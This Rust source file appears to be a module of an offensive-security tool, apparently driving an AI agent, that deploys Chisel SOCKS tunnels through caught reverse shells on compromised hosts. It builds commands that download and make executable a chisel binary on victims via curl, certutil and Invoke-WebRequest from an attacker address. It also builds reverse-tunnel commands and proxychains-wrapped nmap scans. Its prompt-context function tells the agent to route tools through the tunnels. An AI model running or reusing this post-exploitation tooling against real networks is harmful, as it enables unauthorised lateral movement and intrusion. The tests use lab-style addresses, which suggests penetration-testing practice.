//! Chisel auto-pivot — deploy SOCKS tunnels through caught reverse shells
//! so tool traffic routes through compromised hosts automatically.

use serde::{Deserialize, Serialize};
use std::collections::HashMap;

// ── Tunnel state ──────────────────────────────────────────────────

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub enum TunnelState {
    Pending,
    Deploying,
    Active,
    Failed(String),
    Closed,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct PivotTunnel {
    pub id: String,
    pub session_id: String,
    pub target_host: String,
    pub chisel_server_port: u16,
    pub socks_port: u16,
    pub state: TunnelState,
    pub chisel_pid: Option<u32>,
    pub proxychains_config: Option<String>,
    pub created_at: String,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct PivotRoute {
    pub tunnel_id: String,
    pub subnet: String,
    pub via_host: String,
    pub socks_port: u16,
}

// ── Manager ───────────────────────────────────────────────────────

pub struct ChiselPivotManager {
    pub tunnels: Vec<PivotTunnel>,
    pub routes: Vec<PivotRoute>,
    next_id: u64,
    base_socks_port: u16,
    base_server_port: u16,
}

impl ChiselPivotManager {
    pub fn new(base_socks_port: u16, base_server_port: u16) -> Self {
        Self {
            tunnels: Vec::new(),
            routes: Vec::new(),
            next_id: 1,
            base_socks_port,
            base_server_port,
        }
    }

    pub fn create_tunnel(&mut self, session_id: &str, target_host: &str) -> &PivotTunnel {
        let id = format!("pivot-{}", self.next_id);
        let socks_port = self.base_socks_port + (self.next_id as u16 - 1);
        let server_port = self.base_server_port + (self.next_id as u16 - 1);
        self.next_id += 1;
        self.tunnels.push(PivotTunnel {
            id: id.clone(),
            session_id: session_id.to_string(),
            target_host: target_host.to_string(),
            chisel_server_port: server_port,
            socks_port,
            state: TunnelState::Pending,
            chisel_pid: None,
            proxychains_config: None,
            created_at: now_ts(),
        });
        self.tunnels.last().unwrap()
    }

    fn find_mut(&mut self, tunnel_id: &str) -> Option<&mut PivotTunnel> {
        self.tunnels.iter_mut().find(|t| t.id == tunnel_id)
    }

    fn find(&self, tunnel_id: &str) -> Option<&PivotTunnel> {
        self.tunnels.iter().find(|t| t.id == tunnel_id)
    }

    pub fn set_deploying(&mut self, tunnel_id: &str) -> bool {
        if let Some(t) = self.find_mut(tunnel_id) {
            t.state = TunnelState::Deploying;
            return true;
        }
        false
    }

    pub fn set_active(&mut self, tunnel_id: &str, pid: u32) -> bool {
        if let Some(t) = self.find_mut(tunnel_id) {
            t.state = TunnelState::Active;
            t.chisel_pid = Some(pid);
            t.proxychains_config = Some(proxychains_entry(t.socks_port));
            return true;
        }
        false
    }

    pub fn set_failed(&mut self, tunnel_id: &str, reason: &str) -> bool {
        if let Some(t) = self.find_mut(tunnel_id) {
            t.state = TunnelState::Failed(reason.to_string());
            return true;
        }
        false
    }

    pub fn close_tunnel(&mut self, tunnel_id: &str) -> bool {
        if let Some(t) = self.find_mut(tunnel_id) {
            t.state = TunnelState::Closed;
            t.chisel_pid = None;
            self.routes.retain(|r| r.tunnel_id != tunnel_id);
            return true;
        }
        false
    }

    pub fn add_route(&mut self, tunnel_id: &str, subnet: &str) -> bool {
        let Some(t) = self.find(tunnel_id) else { return false };
        if t.state != TunnelState::Active {
            return false;
        }
        self.routes.push(PivotRoute {
            tunnel_id: tunnel_id.to_string(),
            subnet: subnet.to_string(),
            via_host: t.target_host.clone(),
            socks_port: t.socks_port,
        });
        true
    }

    pub fn active_tunnels(&self) -> Vec<&PivotTunnel> {
        self.tunnels.iter().filter(|t| t.state == TunnelState::Active).collect()
    }

    pub fn tunnel_for_host(&self, host: &str) -> Option<&PivotTunnel> {
        self.tunnels.iter().find(|t| t.target_host == host && t.state == TunnelState::Active)
    }

    pub fn tunnel_state(&self, tunnel_id: &str) -> Option<&TunnelState> {
        self.find(tunnel_id).map(|t| &t.state)
    }

    pub fn routes_for_tunnel(&self, tunnel_id: &str) -> Vec<&PivotRoute> {
        self.routes.iter().filter(|r| r.tunnel_id == tunnel_id).collect()
    }

    pub fn route_for_subnet(&self, subnet: &str) -> Option<&PivotRoute> {
        self.routes.iter().find(|r| r.subnet == subnet)
    }

    pub fn remove_tunnel(&mut self, tunnel_id: &str) {
        self.routes.retain(|r| r.tunnel_id != tunnel_id);
        self.tunnels.retain(|t| t.id != tunnel_id);
    }
}

// ── Shell commands for deployment ─────────────────────────────────

pub fn chisel_server_command(listen_port: u16) -> String {
    format!("chisel server --reverse --port {listen_port}")
}

pub fn chisel_client_command(server_addr: &str, server_port: u16, socks_port: u16) -> String {
    format!(
        "chisel client {server_addr}:{server_port} R:socks://0.0.0.0:{socks_port}",
        server_addr = server_addr,
        server_port = server_port,
        socks_port = socks_port,
    )
}

pub fn upload_chisel_command(session_shell: &str, chisel_url: &str, dest: &str) -> String {
    match session_shell {
        "powershell" | "ps" => format!(
            "Invoke-WebRequest -Uri '{chisel_url}' -OutFile '{dest}'"
        ),
        "cmd" => format!(
            "certutil -urlcache -f {chisel_url} {dest}"
        ),
        _ => format!(
            "curl -sLo {dest} {chisel_url} && chmod +x {dest}"
        ),
    }
}

pub fn proxychains_entry(socks_port: u16) -> String {
    format!("socks5 127.0.0.1 {socks_port}")
}

pub fn proxychains_config_file(tunnels: &[&PivotTunnel]) -> String {
    let mut lines = vec![
        "[ProxyList]".to_string(),
    ];
    for t in tunnels {
        if t.state == TunnelState::Active {
            lines.push(format!("socks5 127.0.0.1 {}", t.socks_port));
        }
    }
    lines.join("\n")
}

pub fn proxychains_wrap(command: &str, socks_port: u16) -> String {
    format!("proxychains4 -q -f <(echo '[ProxyList]\nsocks5 127.0.0.1 {socks_port}') {command}")
}

pub fn nmap_through_tunnel(target: &str, socks_port: u16) -> String {
    format!(
        "proxychains4 -q -f <(echo '[ProxyList]\\nsocks5 127.0.0.1 {socks_port}') nmap -sT -Pn {target}"
    )
}

// ── Agent prompt integration ──────────────────────────────────────

pub fn pivot_context(tunnels: &[&PivotTunnel], routes: &[&PivotRoute]) -> String {
    if tunnels.is_empty() {
        return "No active pivot tunnels.".into();
    }
    let mut out = format!("ACTIVE PIVOT TUNNELS: {}\n", tunnels.len());
    for t in tunnels {
        out.push_str(&format!(
            "• {} via {} (SOCKS5 127.0.0.1:{})\n",
            t.id, t.target_host, t.socks_port
        ));
    }
    if !routes.is_empty() {
        out.push_str("\nROUTABLE SUBNETS:\n");
        for r in routes {
            out.push_str(&format!(
                "• {} via {} (SOCKS5 127.0.0.1:{})\n",
                r.subnet, r.via_host, r.socks_port
            ));
        }
    }
    out.push_str("\nUse proxychains4 to route tools through these tunnels.");
    out
}

pub fn tunnel_established_event(tunnel: &PivotTunnel) -> String {
    serde_json::json!({
        "event": "pivot:established",
        "tunnel_id": tunnel.id,
        "target_host": tunnel.target_host,
        "socks_port": tunnel.socks_port,
        "message": format!("SOCKS5 tunnel active via {}", tunnel.target_host)
    })
    .to_string()
}

pub fn tunnel_closed_event(tunnel_id: &str, target_host: &str) -> String {
    serde_json::json!({
        "event": "pivot:closed",
        "tunnel_id": tunnel_id,
        "target_host": target_host,
        "message": format!("Pivot tunnel through {} closed", target_host)
    })
    .to_string()
}

// ── Helpers ───────────────────────────────────────────────────────

fn now_ts() -> String {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs().to_string())
        .unwrap_or_default()
}

// ── Tests ─────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn mgr() -> ChiselPivotManager {
        ChiselPivotManager::new(1080, 8443)
    }

    #[test]
    fn create_tunnel_assigns_id_and_ports() {
        let mut m = mgr();
        let t = m.create_tunnel("sess-1", "10.10.10.5");
        assert_eq!(t.id, "pivot-1");
        assert_eq!(t.socks_port, 1080);
        assert_eq!(t.chisel_server_port, 8443);
        assert_eq!(t.state, TunnelState::Pending);
    }

    #[test]
    fn sequential_tunnels_get_incremental_ports() {
        let mut m = mgr();
        m.create_tunnel("s1", "10.10.10.5");
        let t2 = m.create_tunnel("s2", "10.10.10.6").clone();
        assert_eq!(t2.socks_port, 1081);
        assert_eq!(t2.chisel_server_port, 8444);
    }

    #[test]
    fn set_deploying_transitions_state() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        assert!(m.set_deploying(&id));
        assert_eq!(m.tunnel_state(&id), Some(&TunnelState::Deploying));
    }

    #[test]
    fn set_active_stores_pid() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_deploying(&id);
        assert!(m.set_active(&id, 12345));
        let t = m.find(&id).unwrap();
        assert_eq!(t.state, TunnelState::Active);
        assert_eq!(t.chisel_pid, Some(12345));
        assert!(t.proxychains_config.is_some());
    }

    #[test]
    fn set_failed_records_reason() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        assert!(m.set_failed(&id, "connection refused"));
        assert_eq!(m.tunnel_state(&id), Some(&TunnelState::Failed("connection refused".into())));
    }

    #[test]
    fn close_tunnel_clears_pid_and_routes() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 999);
        m.add_route(&id, "10.10.10.0/24");
        assert!(m.close_tunnel(&id));
        let t = m.find(&id).unwrap();
        assert_eq!(t.state, TunnelState::Closed);
        assert_eq!(t.chisel_pid, None);
        assert!(m.routes_for_tunnel(&id).is_empty());
    }

    #[test]
    fn add_route_requires_active() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        assert!(!m.add_route(&id, "10.10.10.0/24"));
        m.set_active(&id, 1);
        assert!(m.add_route(&id, "10.10.10.0/24"));
    }

    #[test]
    fn active_tunnels_filters() {
        let mut m = mgr();
        let id1 = m.create_tunnel("s1", "10.10.10.5").id.clone();
        let id2 = m.create_tunnel("s2", "10.10.10.6").id.clone();
        m.set_active(&id1, 1);
        assert_eq!(m.active_tunnels().len(), 1);
        m.set_active(&id2, 2);
        assert_eq!(m.active_tunnels().len(), 2);
    }

    #[test]
    fn tunnel_for_host_finds_active() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        assert!(m.tunnel_for_host("10.10.10.5").is_none());
        m.set_active(&id, 1);
        assert!(m.tunnel_for_host("10.10.10.5").is_some());
    }

    #[test]
    fn route_for_subnet_finds() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 1);
        m.add_route(&id, "192.168.1.0/24");
        let r = m.route_for_subnet("192.168.1.0/24").unwrap();
        assert_eq!(r.via_host, "10.10.10.5");
        assert_eq!(r.socks_port, 1080);
    }

    #[test]
    fn remove_tunnel_clears_all() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 1);
        m.add_route(&id, "10.10.10.0/24");
        m.remove_tunnel(&id);
        assert!(m.tunnels.is_empty());
        assert!(m.routes.is_empty());
    }

    #[test]
    fn chisel_server_command_format() {
        let cmd = chisel_server_command(8443);
        assert_eq!(cmd, "chisel server --reverse --port 8443");
    }

    #[test]
    fn chisel_client_command_format() {
        let cmd = chisel_client_command("10.10.14.1", 8443, 1080);
        assert!(cmd.contains("10.10.14.1:8443"));
        assert!(cmd.contains("R:socks://0.0.0.0:1080"));
    }

    #[test]
    fn upload_chisel_linux() {
        let cmd = upload_chisel_command("bash", "http://10.10.14.1/chisel", "/tmp/chisel");
        assert!(cmd.contains("curl"));
        assert!(cmd.contains("chmod +x"));
    }

    #[test]
    fn upload_chisel_windows_ps() {
        let cmd = upload_chisel_command("powershell", "http://10.10.14.1/chisel.exe", "C:\\chisel.exe");
        assert!(cmd.contains("Invoke-WebRequest"));
    }

    #[test]
    fn upload_chisel_windows_cmd() {
        let cmd = upload_chisel_command("cmd", "http://10.10.14.1/chisel.exe", "C:\\chisel.exe");
        assert!(cmd.contains("certutil"));
    }

    #[test]
    fn proxychains_entry_format() {
        assert_eq!(proxychains_entry(1080), "socks5 127.0.0.1 1080");
    }

    #[test]
    fn proxychains_config_file_multiple() {
        let mut m = mgr();
        let id1 = m.create_tunnel("s1", "10.10.10.5").id.clone();
        let id2 = m.create_tunnel("s2", "10.10.10.6").id.clone();
        m.set_active(&id1, 1);
        m.set_active(&id2, 2);
        let active: Vec<&PivotTunnel> = m.active_tunnels();
        let cfg = proxychains_config_file(&active);
        assert!(cfg.contains("[ProxyList]"));
        assert!(cfg.contains("socks5 127.0.0.1 1080"));
        assert!(cfg.contains("socks5 127.0.0.1 1081"));
    }

    #[test]
    fn proxychains_wrap_format() {
        let cmd = proxychains_wrap("nmap -sT 10.10.10.0/24", 1080);
        assert!(cmd.contains("socks5 127.0.0.1 1080"));
        assert!(cmd.contains("nmap -sT 10.10.10.0/24"));
    }

    #[test]
    fn nmap_through_tunnel_format() {
        let cmd = nmap_through_tunnel("10.10.10.0/24", 1080);
        assert!(cmd.contains("nmap -sT -Pn 10.10.10.0/24"));
        assert!(cmd.contains("1080"));
    }

    #[test]
    fn pivot_context_empty() {
        let ctx = pivot_context(&[], &[]);
        assert_eq!(ctx, "No active pivot tunnels.");
    }

    #[test]
    fn pivot_context_with_tunnels_and_routes() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 1);
        m.add_route(&id, "10.10.10.0/24");
        let active = m.active_tunnels();
        let routes: Vec<&PivotRoute> = m.routes_for_tunnel(&id);
        let ctx = pivot_context(&active, &routes);
        assert!(ctx.contains("ACTIVE PIVOT TUNNELS: 1"));
        assert!(ctx.contains("10.10.10.5"));
        assert!(ctx.contains("ROUTABLE SUBNETS"));
        assert!(ctx.contains("10.10.10.0/24"));
    }

    #[test]
    fn tunnel_established_event_valid_json() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 1);
        let t = m.find(&id).unwrap();
        let e = tunnel_established_event(t);
        let v: serde_json::Value = serde_json::from_str(&e).unwrap();
        assert_eq!(v["event"], "pivot:established");
        assert_eq!(v["tunnel_id"], "pivot-1");
    }

    #[test]
    fn tunnel_closed_event_valid_json() {
        let e = tunnel_closed_event("pivot-1", "10.10.10.5");
        let v: serde_json::Value = serde_json::from_str(&e).unwrap();
        assert_eq!(v["event"], "pivot:closed");
    }

    #[test]
    fn nonexistent_tunnel_operations_fail() {
        let mut m = mgr();
        assert!(!m.set_deploying("nope"));
        assert!(!m.set_active("nope", 1));
        assert!(!m.set_failed("nope", "x"));
        assert!(!m.close_tunnel("nope"));
        assert!(!m.add_route("nope", "10.0.0.0/8"));
    }

    #[test]
    fn multiple_routes_per_tunnel() {
        let mut m = mgr();
        let id = m.create_tunnel("s1", "10.10.10.5").id.clone();
        m.set_active(&id, 1);
        m.add_route(&id, "10.10.10.0/24");
        m.add_route(&id, "172.16.0.0/16");
        assert_eq!(m.routes_for_tunnel(&id).len(), 2);
    }
}
